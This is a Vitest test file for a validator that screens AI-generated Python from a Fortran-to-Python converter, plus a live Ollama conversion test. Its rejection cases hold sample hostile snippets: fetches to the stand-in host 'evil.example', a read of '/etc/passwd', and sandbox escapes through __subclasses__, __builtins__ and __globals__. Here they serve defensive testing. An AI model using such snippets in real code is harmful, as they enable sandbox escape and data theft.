// AI-output checker and live AI providers (task 8). Needs Docker and fortran-lab-python.
// The live Ollama test runs only with OLLAMA_LIVE=1 (it is slow on CPU).
import { describe, it, expect } from 'vitest';
import { readFileSync, readdirSync } from 'node:fs';
import { createPythonValidator } from '../src/converters/validatePython.js';
import { createConverterService, createRulesProvider } from '../src/converters/index.js';
import { createOllamaProvider } from '../src/converters/providers/ollama.js';
import { convertFortran } from '../src/converters/fortran/index.js';
import { imageExists } from './helpers/batch.js';

const ready = imageExists('fortran-lab-python:latest');
const validate = createPythonValidator();
const root = new URL('../../', import.meta.url);

describe.skipIf(!ready)('Python checker for AI output', () => {
  it('accepts every program the rules converter produces (presets and fixtures)', async () => {
    const catalog = JSON.parse(readFileSync(new URL('presets/presets.json', root), 'utf8'));
    const sources = [
      ...catalog.map((p) => [readFileSync(new URL(`presets/${p.file}`, root), 'utf8'), p.form]),
      ...readdirSync(new URL('server/test/fixtures/convert/', root)).map((f) => [readFileSync(new URL(`server/test/fixtures/convert/${f}`, root), 'utf8'), f.endsWith('.f') ? 'fixed' : 'free']),
    ];
    const results = await Promise.all(sources.map(([src, form]) => validate(convertFortran(src, form).python)));
    expect(results.filter((r) => !r.ok)).toEqual([]);
  }, 60000);

  it.each([
    ['import os\nprint(1)', /imports os/],
    ['import js\njs.fetch("https://evil.example")\nprint(1)', /imports js/],
    ['from pyodide.http import pyfetch\nprint(1)', /imports from pyodide/],
    ['import numpy as np\nnp.save("x", 1)\nprint(1)', /uses \.save/],
    ['print(eval("1+1"))', /calls eval/],
    ['exec("print(1)")', /calls exec/],
    ['open("/etc/passwd").read()\nprint(1)', /calls open/],
    ['print(().__class__.__bases__[0].__subclasses__())', /uses __subclasses__|uses __class__/],
    ['__builtins__["eval"]("1")\nprint(1)', /uses __builtins__/],
    ['from . import x\nprint(1)', /imports from/],
    ['import numpy as np\nx = np.zeros(3)', /never calls print/],
    ['def f(:\n  pass', /not valid Python/],
    ['print(print.__globals__)', /uses __globals__/],
    ['print((1).__class__)', /uses __class__/],
    ["import sys\nsys.modules['js'].fetch('https://evil.example')\nprint(1)", /uses \.modules/],
  ])('rejects %j', async (code, reason) => {
    const r = await validate(code);
    expect(r.ok).toBe(false);
    expect(r.reason).toMatch(reason);
  }, 30000);

  it('reports when the checker image is missing instead of approving', async () => {
    const r = await createPythonValidator({ image: 'fortran-lab-python:does-not-exist' })('print(1)');
    expect(r).toMatchObject({ ok: false, unavailable: true });
    expect(r.reason).toMatch(/missing/);
  }, 30000);
});

const live = process.env.OLLAMA_LIVE === '1';
describe.skipIf(!live || !ready)('live Ollama (OLLAMA_LIVE=1)', () => {
  it('converts an unsupported program through Ollama, and only returns checked code', async () => {
    const model = process.env.OLLAMA_MODEL ?? 'llama3.2:3b';
    const svc = createConverterService({ providers: [createRulesProvider(), createOllamaProvider({ model })], validate });
    const src = 'program countdown\n  integer :: i\n  i = 3\n10 print *, i\n  i = i - 1\n  if (i > 0) goto 10\nend program\n';
    try {
      const out = await svc.convert({ source: src });
      expect(out.provider).toBe('ollama');
      expect((await validate(out.python)).ok).toBe(true);
      console.log(`Ollama (${model}) produced:\n${out.python}`);
    } catch (e) {
      // A small model may write code the checker rejects; that must surface as INVALID_OUTPUT
      expect(['INVALID_OUTPUT', 'PROVIDER_ERROR']).toContain(e.code);
      console.log(`Ollama (${model}) result rejected: ${e.code}: ${e.message}`);
    }
  }, 300000);
});
